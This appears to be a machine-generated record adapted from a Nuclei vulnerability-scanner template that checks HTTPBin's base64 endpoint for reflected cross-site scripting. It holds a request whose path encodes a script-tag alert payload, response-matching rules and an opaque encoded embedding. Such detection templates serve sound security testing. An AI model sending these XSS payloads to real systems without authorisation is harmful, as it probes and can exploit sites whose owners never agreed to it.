# Slot: df28a3abd0add556
## Domain
security/nuclei/high

## Invariant
HTTPBin - Cross-Site Scripting

## Context
tags: xss, httpbin, oss, vuln
cwe: CWE-80
provenance: nuclei-templates/http/vulnerabilities/httpbin/httpbin-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/base64/PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+']

## Gate
- regex part=body values=['^<script>alert\\(document.domain\\)</script>$'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
4/D6+CEABP3lCQ/4ERkXDu4S/gQZGAnc8BEE7vzUA+v1+QcG+/gFGhUF8RX19AcJ/AMRCfQG//MPGvgM7wbWHRMRB/D0/PcD/CkPHALuBvbk++32AgP5DxYK4/Ad/en8IxH2cfoVAPkW8ezd/REI7w/m/u/pBQP+/fcgCgIUARH+CwIHCAX1Cgb6EO8J8AH1/gP2EvXxCCHr8uscBgkK9v75/CYL0QEdA/vt9P/m+/ADCwsKCO7XHQT28QcM/e359AobDgcREvIyHfX76/kF+A0C8AX/8Ob4/R0WCurz7IH68/3r6vn/9QsfF/HTB/kS2f0M8unu9gryLQMQ7AAAGNsKFQAIEgn1+/ziB/3s5hfzBgsAFPsX7AEFDRMI8u4T9Qn3GPn6J/sMAwnu9vQVDwMN8QYU6g4aBfXo4fMPBqH+Fwvs9h3a6A8OFfr2DCIT/wAB8P5CEgMI8BQG/wAADv31AQDzBgTpBvD6/vYLCBbwDAbmABQGCejt/gn+BgPq

## Metadata
- source: marked
- severity: high
